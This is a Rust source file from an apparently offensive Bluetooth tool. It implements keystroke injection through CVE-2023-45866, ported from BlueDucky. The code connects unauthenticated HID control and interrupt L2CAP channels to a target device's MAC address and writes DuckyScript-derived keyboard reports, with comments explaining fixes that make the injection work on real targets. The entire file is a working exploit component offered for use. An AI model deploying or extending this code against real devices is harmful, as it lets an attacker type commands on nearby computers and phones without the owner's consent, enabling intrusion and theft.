//! Raw L2CAP HID injection (Linux only).
//!
//! Ports the classic BlueDucky transport (CVE-2023-45866, "unauthenticated
//! Bluetooth HID"): the target's HID host accepts an inbound HID connection
//! with no pairing/authentication. That HID connection is TWO L2CAP channels,
//! per the Bluetooth HID profile:
//!   * HID **Control**   PSM 0x0011 -- opened first; establishes the session.
//!   * HID **Interrupt** PSM 0x0013 -- carries the input reports.
//! Keyboard reports are written to the interrupt channel; both sockets are kept
//! open for the duration (closing control tears the session down). A previous
//! version connected a single channel to PSM 0x11 and wrote reports there,
//! which is not a valid HID session -- the host drops interrupt data with no
//! control channel.
//!
//! Hardware path: NOT validated from the dev box (no Linux BT stack there).
//! Per project rule, never claim hardware-verified without on-device
//! confirmation -- the sockaddr layout is unit-tested in `addr.rs` (correct
//! BlueZ byte order) and the two-channel sequence matches the reference
//! BlueDucky implementation, but the end-to-end inject must be confirmed on a
//! real Pi against a real target.

use crate::addr::{sockaddr_l2_for_psm, PSM_HID_CONTROL, PSM_HID_INTERRUPT};
use crate::hid::HidStep;
use anyhow::{Context, Result};

/// `BTPROTO_L2CAP` from `bluetooth/bluetooth.h`. The `libc` crate exports
/// `AF_BLUETOOTH` but NOT the BlueZ per-protocol constants, so define it here
/// (it is a stable ABI value: 0).
const BTPROTO_L2CAP: libc::c_int = 0;

/// Open + connect one L2CAP SEQPACKET socket to `mac` on `psm`. Returns the fd
/// (caller owns it and must close). `unsafe`: raw libc socket calls.
unsafe fn connect_l2cap(mac: &str, psm: u16) -> Result<libc::c_int> {
    let sockaddr = sockaddr_l2_for_psm(mac, psm)?;
    let fd = libc::socket(libc::AF_BLUETOOTH, libc::SOCK_SEQPACKET, BTPROTO_L2CAP);
    if fd < 0 {
        anyhow::bail!(
            "l2cap socket (psm {psm:#06x}): {}",
            std::io::Error::last_os_error()
        );
    }
    let ret = libc::connect(
        fd,
        sockaddr.as_ptr() as *const libc::sockaddr,
        sockaddr.len() as libc::socklen_t,
    );
    if ret < 0 {
        let err = std::io::Error::last_os_error();
        libc::close(fd);
        anyhow::bail!("l2cap connect to {mac} (psm {psm:#06x}): {err}");
    }
    Ok(fd)
}

/// Connect the target's HID control+interrupt channels and play `steps` on the
/// interrupt channel in order: each report is written (with `base_delay_ms`
/// after it so keypresses don't merge), and each `HidStep::Delay(ms)` sleeps
/// that long (honoring DuckyScript DELAYs, e.g. the pause after GUI for the
/// launcher to open). Returns Ok once the full payload is on the wire.
pub async fn inject_l2cap(mac: &str, steps: &[HidStep], base_delay_ms: u64) -> Result<()> {
    let mac_owned = mac.to_string();
    let steps_owned: Vec<HidStep> = steps.to_vec();

    // Blocking socket ops inside spawn_blocking -- connect/write to a nearby BT
    // device are sub-second, but a dead target shouldn't stall the async
    // runtime.
    tokio::task::spawn_blocking(move || unsafe {
        // 1. Control channel first (establishes the HID session).
        let ctrl_fd = connect_l2cap(&mac_owned, PSM_HID_CONTROL).context("HID control channel")?;

        // 2. Interrupt channel (carries the input reports). Keep control open.
        let intr_fd = match connect_l2cap(&mac_owned, PSM_HID_INTERRUPT) {
            Ok(fd) => fd,
            Err(e) => {
                libc::close(ctrl_fd);
                return Err(e).context("HID interrupt channel");
            }
        };

        let result = (|| -> Result<()> {
            for step in &steps_owned {
                match step {
                    HidStep::Report(report) => {
                        // Bluetooth HIDP requires a 1-byte transaction
                        // header (0xA1 = DATA/Input-Report) in front of
                        // every payload on the Interrupt channel -- a raw
                        // USB HID boot report alone is not a valid HIDP
                        // PDU. See hid::hidp_wire_report's doc comment for
                        // why this was the actual reason injection
                        // reported success while doing nothing on a real
                        // target.
                        let wire = crate::hid::hidp_wire_report(report);
                        let n = libc::write(
                            intr_fd,
                            wire.as_ptr() as *const libc::c_void,
                            wire.len(),
                        );
                        if n < 0 {
                            anyhow::bail!(
                                "l2cap write to {mac_owned}: {}",
                                std::io::Error::last_os_error()
                            );
                        }
                        if base_delay_ms > 0 {
                            std::thread::sleep(std::time::Duration::from_millis(base_delay_ms));
                        }
                    }
                    HidStep::Delay(ms) => {
                        std::thread::sleep(std::time::Duration::from_millis(*ms));
                    }
                }
            }
            Ok(())
        })();

        libc::close(intr_fd);
        libc::close(ctrl_fd);
        result
    })
    .await
    .context("l2cap task join")??;

    Ok(())
}
